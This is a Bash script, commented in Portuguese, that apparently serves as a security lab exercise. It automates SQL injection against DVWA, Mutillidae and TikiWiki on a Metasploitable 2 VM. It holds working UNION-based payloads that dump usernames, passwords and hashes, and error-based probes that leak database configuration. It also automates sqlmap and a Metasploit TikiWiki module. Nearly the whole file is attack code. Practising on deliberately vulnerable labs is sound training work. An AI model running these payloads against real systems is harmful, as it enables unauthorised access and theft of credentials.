#!/bin/bash
# Executa os testes de SQL Injection nos 3 sites da VM Metasploitable 2.
#
# Uso (dentro da Kali):
#   bash scripts/executar_testes_metasploitable.sh            # todos os sites
#   bash scripts/executar_testes_metasploitable.sh dvwa
#   bash scripts/executar_testes_metasploitable.sh mutillidae
#   bash scripts/executar_testes_metasploitable.sh tikiwiki
#
# Variavel opcional:
#   BASE=http://192.168.5.2:8081
#
# Observacao: a VM Metasploitable roda no host macOS (QEMU) e publica a porta 80
# na porta 8081 do host. A Kali acessa o host pelo gateway 192.168.5.2.

set -uo pipefail

BASE="${BASE:-http://192.168.5.2:8081}"
COOKIE_HOST="$(printf '%s' "$BASE" | sed -E 's#https?://([^/:]+).*#\1#')"
BASE_PORT="$(printf '%s' "$BASE" | sed -nE 's#^https?://[^/:]+:([0-9]+).*#\1#p')"
BASE_PORT="${BASE_PORT:-80}"
DVWA_BASE="$BASE/dvwa"
MUT_BASE="$BASE/mutillidae"
TIKI_BASE="$BASE/tikiwiki"
TMPDIR="$(mktemp -d)"
trap 'rm -rf "$TMPDIR"' EXIT

banner() {
  echo
  echo "======================================================================"
  echo "$*"
  echo "======================================================================"
}

http_code() {
  curl -s -o /dev/null -w '%{http_code}' --max-time 10 "$1" || echo "000"
}

check_targets() {
  banner "VERIFICACAO DOS ALVOS — $BASE"
  printf 'DVWA       -> HTTP %s\n' "$(http_code "$DVWA_BASE/login.php")"
  printf 'Mutillidae -> HTTP %s\n' "$(http_code "$MUT_BASE/index.php")"
  printf 'TikiWiki   -> HTTP %s\n' "$(http_code "$TIKI_BASE/tiki-listpages.php")"
  echo
  echo "Se algum alvo retornar 000, a VM ainda esta inicializando ou a porta 8081"
  echo "nao esta acessivel a partir da Kali."
}

# ---------------------------------------------------------------------------
# Site 1 — DVWA (UNION-based)
# ---------------------------------------------------------------------------
test_dvwa() {
  banner "SITE 1 — DVWA (UNION-based)"
  local jar="$TMPDIR/dvwa-cookies.txt"
  local html token login_resp payload resp

  html="$(curl -s -c "$jar" "$DVWA_BASE/login.php")"
  token="$(printf '%s' "$html" | sed -nE "s/.*name=['\"]user_token['\"] value=['\"]([^'\"]+)['\"].*/\1/p" | head -1)"

  echo "[*] Login em $DVWA_BASE (admin/password)"
  if [ -n "$token" ]; then
    login_resp="$(curl -s -b "$jar" -c "$jar" -L \
      --data-urlencode 'username=admin' \
      --data-urlencode 'password=password' \
      --data-urlencode 'Login=Login' \
      --data-urlencode "user_token=$token" \
      "$DVWA_BASE/login.php")"
  else
    login_resp="$(curl -s -b "$jar" -c "$jar" -L \
      --data-urlencode 'username=admin' \
      --data-urlencode 'password=password' \
      --data-urlencode 'Login=Login' \
      "$DVWA_BASE/login.php")"
  fi

  if printf '%s' "$login_resp" | grep -qiE 'login failed|username and/or password incorrect'; then
    echo "[!] Falha no login. Confira a credencial padrao do DVWA."
    return 1
  fi
  echo "[+] Login OK"

  # Garante o nivel low: envia o formulario e tambem grava o cookie.
  curl -s -b "$jar" -c "$jar" -o /dev/null \
    --data 'security=low&seclev_submit=Submit' "$DVWA_BASE/security.php"
  printf '%s\tFALSE\t/dvwa\tFALSE\t0\tsecurity\tlow\n' "$COOKIE_HOST" >> "$jar"
  printf '%s\tFALSE\t/\tFALSE\t0\tsecurity\tlow\n' "$COOKIE_HOST" >> "$jar"

  payload="1' UNION SELECT user,password FROM users-- -"
  echo
  echo "[*] Payload:"
  echo "    $payload"
  echo
  echo "[*] Resposta (usuarios e hashes):"

  resp="$(curl -s -b "$jar" -G \
    --data-urlencode "id=$payload" \
    --data-urlencode 'Submit=Submit' \
    "$DVWA_BASE/vulnerabilities/sqli/")"
  printf '%s' "$resp" > "$TMPDIR/dvwa.html"

  python3 - "$TMPDIR/dvwa.html" <<'PY' | tee "$TMPDIR/dvwa.txt"
import html
import re
import sys

data = open(sys.argv[1], encoding="utf-8", errors="replace").read()
blocks = re.findall(r"<pre>(.*?)</pre>", data, re.S)
for block in blocks:
    text = html.unescape(re.sub(r"<br\s*/?>", "\n", block))
    for line in text.splitlines():
        line = line.strip()
        if line:
            print(line)
PY

  if [ ! -s "$TMPDIR/dvwa.txt" ]; then
    echo "[!] Nenhum resultado extraido. O DVWA pode estar em outro nivel de seguranca."
    return 1
  fi

  echo
  echo "[+] DVWA: injecao UNION confirmada; dados da tabela users retornados."
}

# ---------------------------------------------------------------------------
# Site 2 — Mutillidae (UNION-based em user-info.php)
# ---------------------------------------------------------------------------
test_mutillidae() {
  banner "SITE 2 — Mutillidae (UNION-based em user-info.php)"
  local payload resp

  # BEGIN/END delimitam as colunas 2 (username) e 3 (password) na resposta.
  payload="' UNION SELECT 1,concat(0x424547494e3a,username,0x3a,password,0x3a454e44),3,4,5 FROM owasp10.accounts-- -"

  echo "[*] Endpoint: $MUT_BASE/index.php?page=user-info.php"
  echo "[*] Payload (parametro username):"
  echo "    $payload"
  echo
  echo "[*] Resposta (credenciais entre BEGIN: e :END):"

  resp="$(curl -s -b 'security_level=0; showhints=1' -G \
    --data-urlencode 'page=user-info.php' \
    --data-urlencode "username=$payload" \
    --data-urlencode 'password=1234' \
    --data-urlencode 'user-info-php-submit-button=View Account Details' \
    "$MUT_BASE/index.php")"

  printf '%s' "$resp" \
    | grep -oE 'BEGIN:[^<]*:END' \
    | sed 's/^BEGIN://; s/:END$//' \
    | sort -u \
    | tee "$TMPDIR/mutillidae.txt"

  if [ ! -s "$TMPDIR/mutillidae.txt" ]; then
    echo "[!] Nenhuma credencial extraida. Tentando o banco 'metasploit'..."
    payload="' UNION SELECT 1,concat(0x424547494e3a,username,0x3a,password,0x3a454e44),3,4,5 FROM metasploit.accounts-- -"
    resp="$(curl -s -b 'security_level=0; showhints=1' -G \
      --data-urlencode 'page=user-info.php' \
      --data-urlencode "username=$payload" \
      --data-urlencode 'password=1234' \
      --data-urlencode 'user-info-php-submit-button=View Account Details' \
      "$MUT_BASE/index.php")"
    printf '%s' "$resp" \
      | grep -oE 'BEGIN:[^<]*:END' \
      | sed 's/^BEGIN://; s/:END$//' \
      | sort -u \
      | tee "$TMPDIR/mutillidae.txt"
  fi

  if [ ! -s "$TMPDIR/mutillidae.txt" ]; then
    echo "[!] Mutillidae nao retornou dados. Verifique o nivel de seguranca (0/Hosed)."
    return 1
  fi

  echo
  echo "[+] Mutillidae: injecao UNION confirmada; contas e senhas retornadas."
}

# ---------------------------------------------------------------------------
# Site 3 — TikiWiki (error-based / information disclosure em sort_mode)
# ---------------------------------------------------------------------------
test_tikiwiki() {
  banner "SITE 3 — TikiWiki (error-based SQLi em sort_mode)"
  local urls resp found=0

  echo "[*] Testando parametros sort_mode/find que vazam a configuracao do banco."
  echo

  # Varias URLs conhecidas da versao 1.9.x do TikiWiki no Metasploitable.
  urls=(
    "$TIKI_BASE/tiki-listpages.php?find=%27&search=find&sort_mode=1"
    "$TIKI_BASE/tiki-listpages.php?offset=0&sort_mode="
    "$TIKI_BASE/tiki-lastchanges.php?days=1&offset=0&sort_mode="
    "$TIKI_BASE/tiki-list_blogs.php?find=&offset=0&sort_mode="
  )

  for u in "${urls[@]}"; do
    echo "----------------------------------------------------------------------"
    echo "[*] URL: $u"
    resp="$(curl -s --max-time 15 "$u")"

    if printf '%s' "$resp" | grep -qiE 'mysql|sql syntax|database|password'; then
      found=1
      # Mostra apenas as linhas uteis do erro (evita despejar o HTML inteiro).
      printf '%s' "$resp" \
        | grep -iE 'mysql|sql syntax|database|dbname|dbuser|dbpass|password|user[^a-z]' \
        | sed 's/<[^>]*>//g' \
        | sed 's/^[[:space:]]*//; s/[[:space:]]*$//' \
        | grep -v '^$' \
        | head -40
      echo
      echo "[+] Erro de SQL / vazamento de configuracao detectado nessa URL."
      break
    fi
  done

  if [ "$found" -eq 0 ]; then
    echo "[!] Nenhum erro SQL visivel nas URLs testadas; tentando sqlmap/Metasploit..."
  fi

  echo
  echo "[*] Verificacao automatizada com sqlmap (error-based):"
  if command -v sqlmap >/dev/null 2>&1; then
    timeout 150 sqlmap -u "$TIKI_BASE/tiki-listpages.php?find=&search=find&sort_mode=1" \
      --batch --level=1 --risk=1 --technique=E --dbs --disable-coloring 2>&1 \
      | grep -iE 'parameter|injectable|available databases|\[[0-9]+\]|back-end DBMS|not injectable|all tested parameters' \
      | head -40
  else
    echo "[i] sqlmap nao encontrado; a evidencia manual acima ja confirma o erro SQL."
  fi

  echo
  echo "[*] Modulo auxiliar do Metasploit (auxiliary/admin/tikiwiki/tikidblib):"
  if command -v msfconsole >/dev/null 2>&1; then
    cat > "$TMPDIR/tiki.rc" <<EOF
use auxiliary/admin/tikiwiki/tikidblib
set RHOSTS $COOKIE_HOST
set RPORT $BASE_PORT
set URI /tikiwiki
run
exit -y
EOF
    timeout 150 msfconsole -q -r "$TMPDIR/tiki.rc" 2>&1 \
      | grep -iE 'mysql|user|passwd|password|\[\+\]|\[-\]|\[!\]' \
      | head -30
  else
    echo "[i] Metasploit nao encontrado; a evidencia manual acima ja basta."
  fi

  echo
  if [ "$found" -eq 1 ]; then
    echo "[+] TikiWiki: parametro sort_mode suscetivel a injecao (error-based)."
  else
    echo "[i] TikiWiki: confira a saida do sqlmap/Metasploit acima; o erro manual pode"
    echo "    variar conforme a versao (/tikiwiki vs /tikiwiki-old)."
  fi
}

# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
SITE="${1:-all}"

check_targets

case "$SITE" in
  dvwa)        test_dvwa ;;
  mutillidae)  test_mutillidae ;;
  tikiwiki)    test_tikiwiki ;;
  all)
    test_dvwa
    test_mutillidae
    test_tikiwiki
    ;;
  *)
    echo "Uso: $0 [dvwa|mutillidae|tikiwiki|all]"
    exit 2
    ;;
esac

banner "FIM"
